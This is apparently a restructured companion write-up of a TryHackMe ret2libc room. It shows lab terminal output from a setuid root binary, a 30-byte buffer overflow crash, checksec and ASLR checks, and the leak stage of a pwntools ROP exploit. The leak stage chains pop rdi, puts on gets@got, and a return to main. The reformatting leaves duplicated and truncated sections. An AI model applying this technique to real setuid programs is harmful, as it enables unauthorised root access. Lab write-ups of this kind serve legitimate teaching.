# ret2libc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83EED36C9413A0D3`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: ret2libc.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ret2libc.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Unknown
**Difficulty:** 

## Description

This room teaches basic return-oriented programming (ROP), exploitation of binaries and an ASLR bypass.

## Concept

This room teaches basic return-oriented programming (ROP), exploitation of binaries and an ASLR bypass.

## Objective

Reproduce the documented solution for ret2libc and recover the flag.

## Prerequisites

- Before we start. This room is a bit more advanced. If you are new to binary exploitation, reverse engineering, basics of c programming and scripting with Python, I strongly recommend you do the rooms linked below first to get some essential knowledge. Windows x64 Assembly Python Basics Intro To Pwntools Windows Reversing Intro Answer the questions below I know the essentials of binary exploitation

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ret2libc attack
- Architecture
- Running the binary
- Running the binary** (command 2)

## Tools

wget, python, pwntools, gdb, checksec, file, ghidra

## Phases

### exploitation: ****ret2libc attack****

The ret2libc is ROP with a small difference. The difference is that these small chunks of code which we'll be using are in the dynamically linked c library called libc. Why do we use libc? Well, it's already linked to our binary, and libc has some of the functions which are interesting to us. One of the functions which are useful to us is called "system" which lets us execute anything passed to it. Now, what if I tell you that in libc, there is also a string value that looks like this: "/bin/sh"

Documented artifact:
┌──(witty㉿kali)-[~/Downloads]
└─$ ssh andy@{target_ip}                          
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:5OLk24aNLKtWYiNZ+C1A9J71a2CoNOeBX5YyyGq+KlQ.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
andy@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 18.04.5 LTS (GNU/Linux 4.15.0-156-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

 System information disabled due to load higher than 1.0

0 updates can be applied immediately.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

Last login: Sun Sep 12 19:18:45 2021 from {target_ip}
andy@ubuntu:~$ ls
exploit_me
andy@ubuntu:~$ file exploit_me

### analysis: Architecture

The next thing we should check is the architecture of the binary, especially if it's a 32-bit or 64-bit executable. We can do that with the file command. Architecture As you can see we're working with a 64-bit binary. You might ask, why does that matter to us? There are many things we can take from that information, but the crucial section to us is which calling conventions are being used. In short, calling conventions are a set of rules used, for example, when the program is calling functions o

Documented artifact:
andy@ubuntu:~$ file exploit_me
exploit_me: setuid ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=2c771960dddc76d1e69e8f741185d232c7ee6098, not stripped

### analysis: **Running the binary**

When we run a binary, it prompts us to type our name. When we do that, it prints out our name on the screen. Running the binary The first thing that should hit our head when seeing the binary like this in the CTF is if the binary is vulnerable to buffer overflow. Let's try that by simply writing 30 A's instead of our name. Buffer overflow And as we can see, we got a segmentation fault which means that our binary is vulnerable to a buffer overflow attack.

Documented artifact:
andy@ubuntu:~$ ./exploit_me
Type your name:
andy
Your name is: andy

### analysis: **Running the binary** (command 2)

When we run a binary, it prompts us to type our name. When we do that, it prints out our name on the screen. Running the binary The first thing that should hit our head when seeing the binary like this in the CTF is if the binary is vulnerable to buffer overflow. Let's try that by simply writing 30 A's instead of our name. Buffer overflow And as we can see, we got a segmentation fault which means that our binary is vulnerable to a buffer overflow attack.

Documented artifact:
andy@ubuntu:~$ ./exploit_me
Type your name:
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Your name is: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Segmentation fault (core dumped)

### analysis: **Protections**

Another important part of reviewing the binary is looking for binary protections. For that, we can use command checksec, which comes preinstalled with pwntools. Binary protections I'd like to talk about every protection in-depth but this would make this room even longer than it is, but if you followed my advice and completed room Intro To Pwntools, you should have a basic idea of what every protection is doing. The main things we should take from this: The binary has Partial RELRO, which means t

**Expected:** andy@ubuntu:~$ checksec exploit_me
[*] '/home/andy/exploit_me'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
andy@ubuntu:~$ ls -lah
total 416K
drwxr-xr-x 5 andy andy 4.0K Sep 12  2021 .
drwxr-xr-x 3 root root 4.0K Sep 12  2021 ..
-rw------- 1 andy andy    1 Sep 12  2021 .bash_history
-rw-rw-r-- 1 andy andy   44 Sep 12  2021 .bash_profile
-rw-rw-r-- 1 andy andy 3.8K Sep 12  2021 .bashrc
drwx------ 3 andy andy 4.0K Sep 12  2021 .cache
-rw-rw-r-- 1 andy andy   34 Sep 12  2021 .gdbinit
-rw-rw-r-- 1 andy andy 368K Sep 12  2021 .gdbinit-gef.py
drwx------ 3 andy andy 4.0K Sep 12  2021 .gnupg
drwx------ 5 andy andy 4.0K Sep 12  2021 .local
-rw-r--r-- 1 andy andy    0 Sep 12  2021 .sudo_as_admin_successful
-rwsrwxr-x 1 root root 8.2K Sep 12  2021 exploit_me

andy@ubuntu:~$ ./exploit_me
Type your name: 
andy
Your name is: andy
andy@ubuntu:~$ ./exploit_me
Type your name: 
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Your name is: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Segmentation fault (core dumped)

In x86 and x86-64 architectures, the "$RSP" register stands for "Stack Pointer." It is a special-purpose register

### analysis: **Address space layout randomization (ASLR)**

Address space layout randomization is a technique involved in preventing exploitation of memory by randomly arranging the address space positions of key data areas of processes and the positions of the stack, heap and libraries. First of all, we can check if ASLR is turned on in our VM with the command: ASLR check According to this article, number 2 means full randomization. This means the ASLR is turned on. So how does it affect our binary, you might ask? Didn't I say that our binary isn't affe

Documented artifact:
andy@ubuntu:~$ cat /proc/sys/kernel/randomize_va_space
2

### exploitation: **ASLR Bypass**

So, in theory, we need to leak the address of any function which is in libc and is being used in our binary (so it'll be saved in .got.plt). I'll show you how to find these functions later in Ghidra. But how do we leak it? We need some function that can print values and can take a pointer as an argument. The perfect functions for this are puts and printf. So what we can do now is to call puts and, as an argument, pass a pointer to any function that's inside .got.plt. For example: If we call puts

Documented artifact:
andy@ubuntu:~$ cat /proc/sys/kernel/randomize_va_space
2

┌──(witty㉿kali)-[~/Downloads]
└─$ cat /proc/sys/kernel/randomize_va_space
2

**Expected:** show you how to find these functions later in Ghidra.

### analysis: **Finding the leak function**

Now let's find our leak function. In the left upper corner, there's a window called Program Trees, where we can see sections of the program. We're interested in the section called .got.plt that we discussed earlier. Program Trees -> exploit_me -> .got.plt When you double click on that, you should see which functions are in the .got.plt section. On the left, you can see an address next to each function, and that address is exactly the one that we'll be passing to the puts function as an argument.

Documented artifact:
andy@ubuntu:~$ ldd exploit_me
	linux-vdso.so.1 (0x00007ffcf41e0000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f761394f000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f7613d40000)

setuid(0)" is a function call in the C programming language that is used to set the effective user ID (UID) of the process to the root user (UID 0).

In Unix-like systems, different users have different levels of privilege. The root user, with UID 0, has the highest level of privilege and can perform various administrative tasks and access sensitive system resources that regular users cannot. By using "setuid(0)", a program can temporarily elevate its privileges to that of the root user.

This capability is often used in special circumstances, such as when a program needs to perform administrative tasks, manage system resources, or access protected files or directories that require root privileges. However, it should be used judiciously and with a full understanding of the securit

### analysis: Part 1

Importing the library !/usr/bin/env python3 is a shebang that makes our script a standalone executable, which means we don't need to run the script with python3. On the second line, we see from pwn import * which means we're importing everything from the pwn library into our script.

Documented artifact:
#!/usr/bin/env python3
from pwn import *

**Expected:** we see from pwn import * which means we're importing everything from the pwn library into our script.

### analysis: Part 2

Defining variables On the first line, we're assigning the exploit_me binary into the binary variable and then adding this binary to the context. Context is a global variable that automatically sets settings (like architecture, operating system, bit-width) for our binary. So later, when we'll use our binary variable, we don't have to specify every setting manually. On the next line, we're creating a variable called elfso that we can manipulate it with our binary as an ELF object inside of our scr

Documented artifact:
context.binary = binary = './exploit_me'

elf = ELF(binary)
rop = ROP(elf)

libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

p = process()

### analysis: Part 3

First ROP chain Now we have everything ready to start the first ROP chain to leak the libc base address. In the ROP chain, the first thing we do is create the variable payloadand assign our overflow offset (=padding) to it. The basic logic of the ROP leak chain is as follows: 1. Popping the $RDI register for our argument 2. Filling the $RDI register with the address of the gets function 3. Executing the puts function with loaded argument 4. Returning to the main program with already leaked funct

Documented artifact:
padding = b'A'*18
payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(elf.got.gets)
payload += p64(elf.plt.puts)
payload += p64(elf.symbols.main)

**Expected:** Returning to the main program with already leaked function Now let's break down every function in this part so you can fully understand what is going on.

### analysis: Part 4

Sending and processing In this part, you can see that we're using p.recvline() multiple times. With this function, we're getting rid of any unnecessary lines which may be printed in our terminal when running the exploit. We're trying to process the input so that you only see the leaked address being outputted. With p.sendline(payload) we're sending our created leakage payload. And the last thing we need to do is process the leak into a usable format. In its original state, the leak is a byte str

Documented artifact:
p.recvline()
p.sendline(payload)
p.recvline()
leak = u64(p.recvline().strip().ljust(8,b'\0'))
p.recvline()

**Expected:** outputted.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `ret2libc.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ret2libc.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
